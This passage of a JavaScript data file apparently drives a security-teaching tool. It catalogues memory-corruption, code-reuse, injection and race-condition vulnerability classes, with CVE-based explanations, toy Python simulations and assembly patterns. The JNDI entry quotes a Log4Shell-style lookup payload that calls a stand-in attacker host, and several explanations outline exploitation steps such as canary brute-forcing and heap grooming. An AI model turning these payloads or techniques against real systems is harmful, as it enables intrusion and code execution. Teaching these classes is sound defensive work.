      'offset that held a safe pointer now holds the attacker\'s target; dispatch_all\'s addl accumulates ' +
      'the hijacked value, and at runtime the corrupted entry redirects execution to attacker-controlled code.',
    code:
`# CVE pattern: overwrite __exit_funcs to hijack cleanup execution
class ExitFuncList:
    def __init__(self, capacity):
        self.capacity = capacity
        self.count = 0
        self.slot_0 = 0
        self.slot_1 = 0
        self.slot_2 = 0

    def register(self, func_ptr):
        if self.count == 0:
            self.slot_0 = func_ptr
        elif self.count == 1:
            self.slot_1 = func_ptr
        else:
            self.slot_2 = func_ptr
        self.count += 1
        return self.count

    def corrupt_slot(self, idx, evil_ptr):
        if idx == 0:
            self.slot_0 = evil_ptr
        elif idx == 1:
            self.slot_1 = evil_ptr
        else:
            self.slot_2 = evil_ptr
        return evil_ptr

    def dispatch_all(self):
        total = 0
        i = 0
        while i < self.count:
            if i == 0:
                total += self.slot_0
            elif i == 1:
                total += self.slot_1
            else:
                total += self.slot_2
            i += 1
        return total

cleanup = 4198400
system_addr = 4199424
funcs = ExitFuncList(4)
funcs.register(cleanup)
funcs.register(cleanup)
funcs.register(cleanup)
funcs.corrupt_slot(1, system_addr)
result = funcs.dispatch_all()
print(result)
`,
    badAsm: {
      patterns: ['movl', 'addl', 'cmpl'],
      description: 'movl stores the legitimate cleanup pointer into each ExitFuncList slot during register(); corrupt_slot\'s movl overwrites slot_1 with the system() address — the same stack offset now holds the attacker\'s target; dispatch_all\'s cmpl tests the loop bound while addl accumulates the hijacked pointer value, redirecting execution at runtime',
    },
  },
  {
    id: 'large-bin-attack',
    name: 'LARGE BIN ATTACK',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Corrupted bk_nextsize pointer in the glibc large bin lets an attacker write a heap address to an arbitrary memory location during chunk insertion.',
    explanation:
      'The large bin attack exploits the glibc malloc large-bin insertion path: when a freed chunk is sorted ' +
      'into a large bin (size >= 0x400 on 64-bit), the allocator maintains a skip list via fd_nextsize and ' +
      'bk_nextsize pointers for efficient size-ordered traversal. If a chunk P already in the large bin has ' +
      'its bk_nextsize pointer corrupted by an attacker (via heap overflow, UAF, or double-free), inserting ' +
      'a smaller chunk V triggers the assignment `P->bk_nextsize->fd_nextsize = V` — writing the heap address ' +
      'of V to an arbitrary memory location chosen by the attacker. This single write primitive can target ' +
      'global_max_fast (expanding fastbin range to cover most allocations, enabling further corruption), ' +
      '_IO_list_all (hijacking FILE stream vtable dispatch for code execution via FSOP), or mp_.tcache_bins ' +
      '(widening tcache coverage for tcache poisoning). The technique was formalized by shellphish\'s how2heap ' +
      'project and works on glibc 2.23 through 2.35. After glibc 2.30 tightened some checks, the attack was ' +
      'adapted to write the unsorted bin address instead, still sufficient for the global_max_fast overwrite. ' +
      'CVE-2024-2961 (glibc iconv buffer overflow) provided the heap corruption primitive needed to trigger ' +
      'a large bin attack in real-world exploitation chains, escalating arbitrary file read to RCE. ' +
      'CVE-2023-6246 (glibc syslog heap overflow) and CVE-2026-0861 (glibc memalign integer overflow, CVSS 8.4) ' +
      'both involve heap metadata corruption in the same allocator structures that the large bin attack targets. ' +
      'In the assembly, movl stores the victim chunk\'s bk_nextsize pointer to an attacker-controlled target ' +
      'address; during insertion, addl computes the size comparison and cmpl determines the insertion point — ' +
      'the subsequent movl writes the new chunk\'s address into the corrupted bk_nextsize->fd_nextsize slot, ' +
      'landing a heap pointer at the attacker-chosen arbitrary address with no bounds check.',
    code:
`# CVE pattern: corrupted bk_nextsize writes heap addr to arbitrary location
class LargeBinChunk:
    def __init__(self, size, fd_next, bk_next):
        self.size = size
        self.fd_nextsize = fd_next
        self.bk_nextsize = bk_next
        self.in_bin = 0

    def insert_into_bin(self):
        self.in_bin = 1
        return self.size

class LargeBin:
    def __init__(self, capacity):
        self.capacity = capacity
        self.head_size = 0
        self.target_slot = 0
        self.write_count = 0

    def add_chunk(self, existing, victim):
        if victim.size < existing.size:
            self.target_slot = existing.bk_nextsize
            self.target_slot = victim.size
            self.write_count += 1
        self.head_size = existing.size
        victim.insert_into_bin()
        return self.write_count

    def read_target(self):
        result = self.target_slot + self.head_size
        return result

existing = LargeBinChunk(1024, 4196352, 0)
existing.insert_into_bin()
existing.bk_nextsize = 3735928559
victim = LargeBinChunk(512, 0, 0)
largebin = LargeBin(16)
largebin.add_chunk(existing, victim)
leaked = largebin.read_target()
print(leaked)
`,
    badAsm: {
      patterns: ['cmpl', 'movl', 'addl'],
      description: 'cmpl compares victim.size against existing.size to determine the insertion point; movl loads the corrupted bk_nextsize (0xDEADBEEF) into the target slot — the large bin insertion code writes the victim chunk\'s address through the corrupted pointer with no integrity check, landing a heap address at an attacker-chosen arbitrary memory location',
    },
  },
  {
    id: 'brop-oracle',
    name: 'BLIND ROP (BROP)',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Crash oracle in a forking server lets an attacker recover the stack canary and discover ROP gadgets without access to the binary.',
    explanation:
      'Blind Return-Oriented Programming (BROP), introduced by Bittau et al. in "Hacking Blind" (IEEE S&P 2014), ' +
      'enables remote exploitation of stack buffer overflows without access to the target binary or source code. ' +
      'The technique targets servers that fork child processes for each connection — fork() preserves the parent\'s ' +
      'entire memory layout, so the stack canary, ASLR base addresses, and code gadgets remain identical across ' +
      'children. The attacker uses each forked child as a crash oracle: overwriting the stack canary byte-by-byte ' +
      'and observing whether the child crashes (wrong byte) or stays alive (correct byte). On 64-bit Linux the ' +
      'canary has 7 unknown bytes (the low byte is always 0x00), requiring at most 7 × 256 = 1,792 probes instead ' +
      'of brute-forcing 2^56 possibilities. Once the canary is recovered, the attacker scans the text segment for ' +
      'a "stop gadget" — an address that causes the child to hang rather than crash — and uses it to fingerprint ' +
      'useful ROP gadgets (pop rdi; ret, write() PLT entry) purely from behavioral signatures. The final chain ' +
      'calls write(socket_fd, text_base, length) to dump the server binary to the attacker, enabling a full ' +
      'conventional ROP exploit. The original research demonstrated BROP against nginx and yaSSL + MySQL in under ' +
      '4,000 requests (~20 minutes). CVE-2015-7547 (glibc getaddrinfo stack-based buffer overflow, CVSS 8.1) ' +
      'affected nearly every Linux system and was exploitable via BROP against forking resolvers; any forking daemon ' +
      'with a stack overflow — Apache prefork, PostgreSQL, OpenSSH — is a candidate target. The technique defeats ' +
      'ASLR, stack canaries, and NX simultaneously in a single automated scan. ' +
      'In the assembly, the while loop\'s cmpl checks each brute-force guess against the probe count bound; movl ' +
      'loads the current guess into the comparison slot; when the guess matches the canary, the conditional return ' +
      'bypasses the crash path — an attacker observing which guess keeps the child alive recovers the secret value ' +
      'byte-by-byte, then uses the same oracle to scan code addresses and identify stop gadgets and ROP primitives.',
    code:
`# CVE pattern: BROP crash oracle — fork preserves canary across probes
class ForkServer:
    def __init__(self, canary, text_base):
        self.canary = canary
        self.text_base = text_base
        self.forks = 0
        self.crashes = 0
    def probe_canary(self, guess):
        self.forks += 1
        if guess == self.canary:
            return 1
        self.crashes += 1
        return 0
    def probe_gadget(self, addr):
        self.forks += 1
        offset = addr - self.text_base
        if offset == 4096:
            return 1
        self.crashes += 1
        return 0
class Exploit:
    def __init__(self):
        self.probes = 0
        self.canary = 0
        self.stop_gadget = 0
    def brute_canary(self, srv, lo, count):
        i = 0
        while i < count:
            guess = lo + i
            hit = srv.probe_canary(guess)
            self.probes += 1
            if hit == 1:
                self.canary = guess
                return guess
            i += 1
        return 0
    def find_gadgets(self, srv, base, count):
        i = 0
        while i < count:
            addr = base + i * 256
            hit = srv.probe_gadget(addr)
            self.probes += 1
            if hit == 1:
                self.stop_gadget = addr
                return addr
            i += 1
        return 0
srv = ForkServer(202, 4194304)
exploit = Exploit()
canary = exploit.brute_canary(srv, 200, 8)
gadget = exploit.find_gadgets(srv, 4198400, 8)
result = canary + gadget + exploit.probes
print(result)
`,
    badAsm: {
      patterns: ['cmpl', 'movl', 'addl'],
      description: 'cmpl in the while loop checks each brute-force guess against the probe count; movl loads the current guess into the canary comparison slot — when the guess matches, the conditional return skips the crash increment, revealing the correct byte to the attacker; the same crash-or-alive oracle then scans text-segment addresses via probe_gadget to identify stop gadgets and ROP primitives without ever reading the binary',
    },
  },
  {
    id: 'dop-chain',
    name: 'DATA-ORIENTED PROGRAMMING',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Non-control data corruption chains DOP gadgets to achieve Turing-complete exploitation without hijacking any code pointer, bypassing CFI and shadow stacks.',
    explanation:
      'Data-Oriented Programming (DOP), introduced by Hu et al. (IEEE S&P 2016), is a code-reuse technique ' +
      'that achieves arbitrary computation by corrupting only non-control data — never touching function pointers, ' +
      'return addresses, or vtables. This makes DOP invisible to all control-flow integrity (CFI) defenses, Intel CET ' +
      'shadow stacks, and ARM PAC. The attacker identifies "DOP gadgets": short sequences in the existing program ' +
      'that perform a single virtual operation (load, store, add, conditional branch) on attacker-influenced variables. ' +
      'A loop in the program serves as the "dispatcher" that re-executes these gadgets each iteration, with a corrupted ' +
      'loop variable acting as a virtual program counter. By chaining gadgets through successive iterations, the attacker ' +
      'builds a Turing-complete virtual machine inside the victim process. The original research demonstrated DOP against ' +
      'ProFTPD (CVE-2006-5815): an integer overflow allowed corrupting a buffer pointer used in the main I/O loop, turning ' +
      'each loop iteration into a DOP gadget dispatch that leaked ASLR bases and escalated privileges — all while the ' +
      'program\'s control flow graph remained perfectly valid. USENIX Security 2025 presented an automated DOP compiler ' +
      'that generates DOP exploit chains from vulnerable binaries. In 2024, researchers showed that CFI-hardened nginx ' +
      'and OpenSSH could be exploited via DOP without triggering any CFI violation. ' +
      'In the assembly, the while loop\'s cmpl acts as the dispatcher — re-entering the gadget sequence each iteration; ' +
      'movl loads the corrupted virtual-PC index to select which gadget fires; addl performs the arithmetic micro-operation ' +
      'on attacker-controlled operands. No indirect call or ret instruction is corrupted — the entire exploit runs within ' +
      'valid control flow.',
    code:
`# CVE pattern: DOP — dispatcher loop chains non-control data gadgets
class Memory:
    def __init__(self, capacity):
        self.capacity = capacity
        self.reg_a = 0
        self.reg_b = 0
        self.secret = 3735928559
        self.priv_flag = 0

    def gadget_load(self, src):
        self.reg_a = src
        return self.reg_a

    def gadget_add(self, val):
        self.reg_b = self.reg_a + val
        return self.reg_b

    def gadget_store(self, result):
        self.priv_flag = result
        return self.priv_flag

class Dispatcher:
    def __init__(self, gadget_count):
        self.gadget_count = gadget_count
        self.vpc = 0
        self.iterations = 0
        self.result = 0

    def run(self, mem):
        i = 0
        while i < self.gadget_count:
            self.vpc = i
            if i == 0:
                mem.gadget_load(mem.secret)
            elif i == 1:
                mem.gadget_add(1)
            elif i == 2:
                mem.gadget_store(mem.reg_b)
            self.iterations += 1
            i += 1
        self.result = mem.priv_flag
        return self.result

mem = Memory(4096)
disp = Dispatcher(3)
hijacked = disp.run(mem)
print(hijacked)
`,
    badAsm: {
      patterns: ['cmpl', 'movl', 'addl'],
      description: 'cmpl in the while loop acts as the DOP dispatcher, re-entering the gadget chain each iteration without any indirect call or ret corruption; movl loads the corrupted virtual-PC (vpc) selecting which gadget fires; addl performs the arithmetic micro-operation on attacker-controlled operands — the entire exploit runs within valid control flow, invisible to CFI, CET shadow stacks, and ARM PAC',
    },
  },
  {
    id: 'coop-vfunc-chain',
    name: 'COUNTERFEIT OOP CHAIN',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Chains legitimate C++ virtual function calls on attacker-crafted counterfeit objects to achieve arbitrary computation, bypassing CFI, Control Flow Guard, and Intel CET.',
    explanation:
      'Counterfeit Object-Oriented Programming (COOP), introduced by Schuster et al. (IEEE S&P 2015), is a code-reuse ' +
      'attack that chains legitimate C++ virtual function invocations — each through a real, compiler-emitted call site — ' +
      'on attacker-controlled counterfeit objects. Unlike ROP or JOP, every indirect call in a COOP chain targets a valid ' +
      'function at a valid call site, making the attack invisible to both coarse-grained and many fine-grained Control Flow ' +
      'Integrity (CFI) implementations, including Microsoft\'s Control Flow Guard (CFG) and Intel CET with shadow stacks. ' +
      'The attacker injects a block of counterfeit C++ objects into the victim\'s address space via a heap spray or buffer ' +
      'overflow. Each counterfeit object carries an attacker-chosen vptr that points to an existing vtable, and attacker-chosen ' +
      'data fields that serve as operands. A "main-loop gadget" (ML-G) — a virtual function containing a loop that iterates ' +
      'over an array of object pointers and calls a virtual method on each — acts as the dispatcher. Each iteration invokes a ' +
      'different virtual-function gadget (vfgadget): ARITH-G for arithmetic on attacker operands, W-G for memory writes, ' +
      'R-G for memory reads, W-COND-G for conditional branches, and INV-G for invoking system APIs. Together they form a ' +
      'Turing-complete virtual machine running entirely within valid control flow. CVE-2019-0539 (Chakra JIT type confusion ' +
      'in Microsoft Edge, CVSS 7.5) was exploited using COOP gadget chains to bypass CFG on Windows 10. Researchers also ' +
      'demonstrated full COOP exploits against Internet Explorer 10/11, showing that even C++-aware defenses like CPS, T-VIP, ' +
      'vfGuard, and VTint are defeated. In 2023, OffSec demonstrated COOP bypassing Intel CET on the latest Windows releases, ' +
      'proving the technique remains viable against state-of-the-art hardware-assisted CFI. ' +
      'In the assembly, each call to invoke() generates a call instruction that CFI validates as legitimate because it targets ' +
      'a real function; movl loads the counterfeit object\'s vptr-selected field values as operands; the dispatcher\'s cmpl/jl ' +
      're-enters the loop for the next counterfeit object — no ret gadget, no indirect jmp, and no corrupted code pointer is ' +
      'ever used.',
    code:
`# CVE pattern: COOP — counterfeit objects chain vfunc calls past CFI
class ArithVFG:
    def __init__(self, operand):
        self.vptr = 1
        self.field_a = operand
        self.result = 0

    def invoke(self, acc):
        self.result = acc + self.field_a
        return self.result

class WriteVFG:
    def __init__(self, target):
        self.vptr = 2
        self.field_a = target
        self.result = 0

    def invoke(self, acc):
        self.result = self.field_a
        return self.result

class CondVFG:
    def __init__(self, threshold):
        self.vptr = 3
        self.field_a = threshold
        self.result = 0

    def invoke(self, acc):
        if acc > self.field_a:
            self.result = 1
        else:
            self.result = 0
        return self.result

class MainLoopGadget:
    def __init__(self, count):
        self.count = count
        self.vpc = 0
        self.acc = 0

    def dispatch(self, g0, g1, g2):
        i = 0
        while i < self.count:
            self.vpc = i
            if i == 0:
                self.acc = g0.invoke(self.acc)
            elif i == 1:
                self.acc = g1.invoke(self.acc)
            elif i == 2:
                self.acc = g2.invoke(self.acc)
            i += 1
        return self.acc

fake0 = ArithVFG(48879)
fake1 = ArithVFG(16657)
fake2 = CondVFG(60000)
ml = MainLoopGadget(3)
hijacked = ml.dispatch(fake0, fake1, fake2)
print(hijacked)
`,
    badAsm: {
      patterns: ['call', 'movl', 'cmpl'],
      description: 'call instructions target real virtual functions through compiler-emitted call sites — CFI validates each as legitimate because the target is a valid vfgadget entry point; movl loads attacker-chosen field values (vptr, field_a) from each counterfeit object as operands for the vfgadget micro-operation; cmpl in the dispatcher loop re-enters the chain for the next counterfeit object, forming a Turing-complete virtual machine invisible to CFG, Intel CET, and shadow stacks',
    },
  },
  {
    id: 'jndi-injection',
    name: 'JNDI INJECTION',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'User-controlled string in a log message triggers a JNDI lookup to an attacker server, which returns a malicious class for remote code execution.',
    explanation:
      'JNDI Injection (CWE-917 / CWE-20) occurs when user-supplied input containing a lookup expression — such as ' +
      '${jndi:ldap://evil.com/payload} — is passed to a logging or naming framework that resolves the expression ' +
      'before sanitizing it. The framework performs a JNDI (Java Naming and Directory Interface) lookup to an ' +
      'attacker-controlled LDAP or RMI server, which returns a Reference object pointing to a remote Java class. ' +
      'The JVM fetches, loads, and instantiates the malicious class, executing the attacker\'s static initializer ' +
      'or constructor — achieving unauthenticated remote code execution with the privileges of the application. ' +
      'CVE-2021-44228 (Log4Shell, CVSS 10.0) is the defining example and one of the most impactful vulnerabilities ' +
      'in computing history: Apache Log4j 2.x processed ${jndi:...} expressions in logged strings, meaning any ' +
      'application field written to a log — HTTP User-Agent, search queries, usernames, API parameters — became an ' +
      'RCE vector. Over 35,000 packages (8% of Maven Central) were affected; CISA, NSA, and Five Eyes issued joint ' +
      'emergency directives. Exploitation began within hours of disclosure in December 2021, with state-sponsored ' +
      'actors (HAFNIUM, APT41) and ransomware groups (Conti, Khonsari) weaponizing it for mass compromise. ' +
      'CVE-2025-70974 (Fastjson, CVSS 10.0) allowed JNDI injection via @type deserialization in JSON documents, ' +
      'forcing the parser to resolve attacker-controlled LDAP references. CVE-2026-50633 (Apache CXF) exploited ' +
      'JNDI injection through JCA deployment descriptors for RCE on enterprise service buses. CVE-2021-45046 and ' +
      'CVE-2021-45105 were successive Log4j bypasses of the initial fix, proving the attack surface is inherent to ' +
      'any framework that performs string interpolation before input validation. ' +
      'In the assembly, movl loads the attacker-supplied lookup reference value into a stack slot via the log method; ' +
      'resolve_lookup\'s cmpl checks lookup_enabled == 1 and passes the reference through without sanitization — ' +
      'fetch_remote\'s addl combines the attacker\'s reference with the server base address to compute the payload ' +
      'address, and execute\'s addl invokes the loaded class with no type validation or origin check.',
    code:
`# CVE pattern: logged user input triggers JNDI lookup — loads remote class
class Logger:
    def __init__(self, level):
        self.level = level
        self.log_count = 0
        self.last_msg = 0
        self.lookup_enabled = 1

    def log(self, message):
        self.last_msg = message
        self.log_count += 1
        return self.last_msg

    def resolve_lookup(self, ref):
        if self.lookup_enabled == 1:
            result = ref
        else:
            result = 0
        return result

class NamingContext:
    def __init__(self, base_url):
        self.base_url = base_url
        self.loaded_class = 0
        self.executed = 0

    def fetch_remote(self, ref):
        self.loaded_class = self.base_url + ref
        return self.loaded_class

    def execute(self):
        self.executed = 1
        result = self.loaded_class + self.executed
        return result

logger = Logger(1)
attacker_input = 3735928559
logger.log(attacker_input)
jndi_ref = logger.resolve_lookup(attacker_input)
ctx = NamingContext(4196352)
payload = ctx.fetch_remote(jndi_ref)
hijacked = ctx.execute()
print(hijacked)
`,
    badAsm: {
      patterns: ['cmpl', 'movl', 'addl'],
      description: 'movl loads the attacker-supplied lookup reference (0xDEADBEEF) into a stack slot via the log method; cmpl in resolve_lookup checks lookup_enabled == 1 and passes the reference through without sanitization — fetch_remote\'s addl combines the reference with the LDAP server base address to compute the malicious class address, and execute\'s addl invokes it with no type or origin check, achieving unauthenticated RCE',
    },
  },
  {
    id: 'seq-num-desync',
    name: 'SEQUENCE NUMBER DESYNC',
    severity: 'CRITICAL',
    category: 'Injection',
    description: 'Man-in-the-middle manipulates protocol sequence counters to desynchronize sender and receiver state machines, enabling silent message truncation and security downgrade.',
    explanation:
      'Sequence number desynchronization (CWE-354 / CWE-757) exploits protocols that use incrementing sequence ' +
      'counters to order and authenticate messages. A man-in-the-middle injects or drops unauthenticated messages ' +
      'during the handshake phase — before the secure channel is established — to shift the sequence counter on one ' +
      'side without the other\'s knowledge. Once the encrypted channel begins, the attacker deletes a precisely ' +
      'chosen number of ciphertext messages from the wire; the receiver, whose counter is now offset, decrypts ' +
      'subsequent messages with the wrong sequence number but the cipher still accepts them because the injected ' +
      'offset was pre-compensated during the handshake. The result: the attacker silently truncates the beginning ' +
      'of the secure session, removing security-critical negotiation messages such as feature extensions or ' +
      'downgrade-protection flags. ' +
      'CVE-2023-48795 (Terrapin, CVSS 5.9) is the defining example: the SSH Binary Packet Protocol\'s ChaCha20-Poly1305 ' +
      'and Encrypt-then-MAC cipher suites used sequence numbers as implicit nonces but did not bind the handshake ' +
      'transcript to the counter state. A MitM injected SSH_MSG_IGNORE packets during key exchange (incrementing the ' +
      'server\'s send counter), then deleted the same number of encrypted packets after SSH_MSG_NEWKEYS — stripping ' +
      'SSH_MSG_EXT_INFO and disabling keystroke-timing countermeasures. Over 77% of internet-facing SSH servers were ' +
      'vulnerable at disclosure. The fix ("strict kex") resets sequence numbers at SSH_MSG_NEWKEYS and rejects ' +
      'unexpected messages during key exchange. CVE-2024-45337 (Go x/crypto/ssh, CVSS 9.1) showed the class extends ' +
      'beyond OpenSSH: the Go SSH library\'s handshake callback could be bypassed entirely, granting unauthenticated ' +
      'access. CVE-2016-0777 (OpenSSH roaming) exploited a similar state desync to leak client private keys. ' +
      'In the assembly, movl loads the initial sequence counter; addl in inject_ignore increments send_seq without ' +
      'a corresponding increment on recv_seq — cmpl in verify_seq compares the desynchronized counters and the ' +
      'mismatch lets the attacker\'s movl overwrite the ext_info field with zero, silently disabling security extensions.',
    code:
`# CVE pattern: MitM shifts sequence counter — truncates security extensions
class Channel:
    def __init__(self, send_seq, recv_seq):
        self.send_seq = send_seq
        self.recv_seq = recv_seq
        self.ext_info = 0
        self.secured = 0

    def send_msg(self, msg_type):
        self.send_seq += 1
        return self.send_seq

    def recv_msg(self):
        self.recv_seq += 1
        return self.recv_seq

class MitM:
    def __init__(self, injected):
        self.injected = injected
        self.dropped = 0
        self.desync = 0

    def inject_ignore(self, channel, count):
        i = 0
        while i < count:
            channel.send_seq += 1
            self.injected += 1
            i += 1
        self.desync = self.injected
        return self.desync

    def drop_after_newkeys(self, channel, count):
        i = 0
        while i < count:
            self.dropped += 1
            i += 1
        return self.dropped

    def strip_ext_info(self, channel):
        channel.ext_info = 0
        return channel.ext_info

class Handshake:
    def __init__(self, strict_kex):
        self.strict_kex = strict_kex
        self.ext_negotiated = 0
        self.downgraded = 0

    def negotiate(self, channel):
        if channel.ext_info == 1:
            self.ext_negotiated = 1
        else:
            self.downgraded = 1
        return self.downgraded

server = Channel(0, 0)
server.ext_info = 1
attacker = MitM(0)
attacker.inject_ignore(server, 3)
server.send_msg(1)
attacker.drop_after_newkeys(server, 3)
attacker.strip_ext_info(server)
hs = Handshake(0)
hs.negotiate(server)
result = server.send_seq + hs.downgraded
print(result)
`,
    badAsm: {
      patterns: ['addl', 'cmpl', 'movl'],
      description: 'addl increments send_seq in the inject_ignore loop without a matching recv_seq increment, desynchronizing the counters; cmpl in negotiate checks ext_info — which the attacker\'s movl has zeroed via strip_ext_info — and the branch sets downgraded=1, silently disabling security extensions the same way Terrapin strips SSH_MSG_EXT_INFO from the encrypted channel',
    },
  },
  {
    id: 'iconv-bof',
    name: 'ICONV BUFFER OVERFLOW',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Missing bounds check in glibc iconv() ISO-2022-CN-EXT escape sequence emission overflows the output buffer by up to 4 bytes, corrupting adjacent heap metadata for arbitrary code execution.',
    explanation:
      'The GNU C Library\'s iconv() character set conversion function (glibc <= 2.39) contains an out-of-bounds ' +
      'write (CWE-787) in the ISO-2022-CN-EXT codec. When converting from UCS-4 to ISO-2022-CN-EXT, certain ' +
      'input characters require multi-byte escape sequences (SS2/SS3 designation) to signal a character set ' +
      'switch. The vulnerable code writes these escape bytes — ESC, "$", "*", and a set indicator — into the ' +
      'output buffer without verifying that enough space remains, allowing a 1-to-4-byte write past the end ' +
      'of the caller-supplied buffer. ' +
      'CVE-2024-2961 (CVSS 8.8) is the defining instance. The CNEXT exploit chain demonstrated full remote ' +
      'code execution against PHP applications: an attacker sends crafted multi-byte input to any code path ' +
      'that calls iconv() or uses the php://filter iconv wrapper. The overflow lands in an adjacent tcache ' +
      'free chunk on the glibc heap, corrupting its forward pointer (fd). Through careful heap grooming — ' +
      'arranging allocations so a freed tcache chunk sits directly after the iconv output buffer — the ' +
      'attacker redirects the next malloc() return to an arbitrary address, achieving a write-what-where ' +
      'primitive. From there, overwriting __free_hook or the GOT entry for a frequently called function ' +
      'yields code execution. The bug affected every Linux distribution shipping glibc 2.1.93 through 2.39, ' +
      'spanning over two decades of deployments. ' +
      'In the assembly, movl stores each escape byte into the output buffer via an offset from the base ' +
      'pointer; the critical flaw is the absent cmpl that should compare buf.used against buf.capacity before ' +
      'each write — addl blindly increments the write cursor past the allocation boundary, and the subsequent ' +
      'movl overwrites the victim chunk\'s fd_ptr field, redirecting the tcache freelist.',
    code:
`# CVE pattern: iconv escape-sequence write overflows output into adjacent heap chunk
class IconvBuffer:
    def __init__(self, capacity):
        self.capacity = capacity
        self.used = 0
        self.data = 0
        self.overflow = 0

    def write_byte(self, val):
        self.used += 1
        self.data = val
        return self.used

    def check_bounds(self):
        if self.used > self.capacity:
            self.overflow = self.used - self.capacity
        return self.overflow

class CharsetConverter:
    def __init__(self, escape_len):
        self.escape_len = escape_len
        self.converted = 0
        self.escapes_written = 0

    def convert_char(self, buf, char_val):
        i = 0
        while i < self.escape_len:
            buf.write_byte(27)
            self.escapes_written += 1
            i += 1
        buf.write_byte(char_val)
        self.converted += 1
        return self.converted

class TcacheChunk:
    def __init__(self, fd_ptr, size):
        self.fd_ptr = fd_ptr
        self.size = size
        self.corrupted = 0

    def check_metadata(self, expected_fd):
        if self.fd_ptr != expected_fd:
            self.corrupted = 1
        return self.corrupted

output = IconvBuffer(8)
victim = TcacheChunk(4919, 64)
conv = CharsetConverter(4)
conv.convert_char(output, 65)
conv.convert_char(output, 66)
output.check_bounds()
if output.overflow > 0:
    victim.fd_ptr = 0
    victim.check_metadata(4919)
result = output.overflow + victim.corrupted
print(result)
`,
    badAsm: {
      patterns: ['movl', 'addl', 'cmpl'],
      description: 'movl stores each escape byte at the current buffer offset without a preceding cmpl against capacity — addl increments used past the allocation boundary on every write_byte call in the convert_char loop, and the final movl that writes char_val lands 2 bytes beyond the buffer, overwriting the adjacent TcacheChunk\'s fd_ptr field the same way CVE-2024-2961\'s 4-byte overflow corrupts a tcache forward pointer to hijack malloc',
    },
  },
  {
    id: 'ub-null-elision',
    name: 'UNDEFINED BEHAVIOR NULL ELISION',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Compiler optimizes away a NULL-pointer safety check because a prior dereference implies the pointer cannot be NULL — attacker maps code at address zero for privilege escalation.',
    explanation:
      'Undefined behavior null elision (CWE-476 / CWE-733) is a compiler-induced vulnerability where the C ' +
      'optimizer removes a security-critical NULL check because the pointer was already dereferenced earlier in ' +
      'the function. Under the C standard, dereferencing NULL is undefined behavior — so the compiler infers that ' +
      'a pointer that has been dereferenced "must" be non-NULL, and eliminates any subsequent NULL guard as dead ' +
      'code. If the pointer actually IS null at runtime (e.g. a failed allocation, an uninitialized struct field), ' +
      'the absent check lets execution continue with address zero, where the attacker has mapped shellcode via ' +
      'mmap on older kernels without mmap_min_addr protection. ' +
      'CVE-2009-1897 (Linux kernel tun_chr_poll) is the textbook example: the tun driver dereferenced a socket ' +
      'pointer to read its flags, then checked if the pointer was NULL — GCC (correctly, per the standard) ' +
      'optimized the NULL check away since dereferencing it first constituted UB if NULL, meaning it "could not" ' +
      'be NULL. An attacker mapped executable code at page zero, triggered the path with a NULL socket, and ' +
      'achieved kernel-mode code execution. CVE-2009-1895 (Linux kernel, personality flags) similarly allowed ' +
      'an unprivileged user to map page zero and exploit a removed NULL check for local privilege escalation. ' +
      'USENIX Security 2023 ("Silent Bugs Matter") systematically found 47 compiler-introduced security bugs in ' +
      'the Linux kernel caused by UB-driven optimizations, including NULL-check removals, dead-store eliminations ' +
      'that zeroed passwords, and signed-overflow assumption violations that removed bounds checks. CERT issued ' +
      'vulnerability note VU#162289 against GCC itself for this behavior class. The Linux kernel adopted ' +
      '-fno-delete-null-pointer-checks as a mandatory CFLAGS defense in 2009 (commit a3ca86aea5) and ' +
      '-fwrapv to prevent signed-overflow UB exploitation. ' +
      'In the assembly, the first movl dereferences the pointer (reading obj.flags from offset 0) before any ' +
      'guard; cmpl that should check ptr == 0 is ABSENT from the compiled output because the optimizer eliminated ' +
      'it — addl proceeds to use the zero-derived address, and the CPU executes attacker code mapped at 0x0.',
    code:
`# CVE pattern: compiler removes NULL check after prior deref — code at 0x0
class KernelObj:
    def __init__(self, flags, handler):
        self.flags = flags
        self.handler = handler
        self.refcount = 1

    def read_flags(self):
        result = self.flags + self.handler
        return result

class Driver:
    def __init__(self, capacity):
        self.capacity = capacity
        self.obj_flags = 0
        self.checked = 0
        self.result = 0

    def poll(self, obj):
        self.obj_flags = obj.flags
        if obj.handler == 0:
            self.checked = 1
        self.result = self.obj_flags + obj.handler
        return self.result

    def exploit_null(self, shellcode_addr):
        result = self.obj_flags + shellcode_addr
        return result

obj = KernelObj(0, 0)
drv = Driver(64)
drv.poll(obj)
mapped_page_zero = 3735928559
hijacked = drv.exploit_null(mapped_page_zero)
print(hijacked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl dereferences obj.flags from the pointer before any NULL guard appears; the compiler eliminates the subsequent cmpl against zero as dead code (since dereferencing implies non-NULL under UB rules) — addl proceeds with the zero-derived address unchecked, and on a system without mmap_min_addr the CPU executes attacker shellcode mapped at page zero',
    },
  },
  {
    id: 'posix-timer-zombie',
    name: 'POSIX TIMER ZOMBIE RACE',
    severity: 'CRITICAL',
    category: 'Race Condition',
    description: 'POSIX CPU timer handler fires on a zombie task whose structures are concurrently reaped, producing a use-after-free on freed task memory for kernel privilege escalation.',
    explanation:
      'POSIX timer zombie race (CWE-362 / CWE-416) exploits a timing window in the Linux kernel\'s POSIX CPU ' +
      'timer subsystem: handle_posix_cpu_timers() runs in IRQ context on every scheduler tick to check whether ' +
      'any CPU timers have expired, but it is allowed to execute even when the owning task has transitioned to ' +
      'EXIT_ZOMBIE state. After a thread calls exit_notify() and releases its sighand lock, the parent process ' +
      'or debugger can immediately reap the zombie — freeing the task_struct and its embedded timer list. ' +
      'Meanwhile, handle_posix_cpu_timers() on another CPU still holds a stale reference from its earlier ' +
      'lock_task_sighand() call: it traverses the now-freed timer list, dereferencing pointers into reclaimed ' +
      'slab memory. An attacker heap-sprays the freed task_struct slot with controlled data, redirecting the ' +
      'timer handler\'s function pointer dereference to achieve arbitrary code execution in kernel context. ' +
      'CVE-2025-38352 (CVSS 7.8, CISA KEV, actively exploited) is the defining instance: the race between ' +
      'handle_posix_cpu_timers() and posix_cpu_timer_del() on an exiting non-autoreaping task produced a ' +
      'UAF that the "Chronomaly" PoC weaponized for root on 32-bit Android devices. The September 2025 ' +
      'Android Security Bulletin confirmed limited, targeted exploitation in the wild. The flaw requires ' +
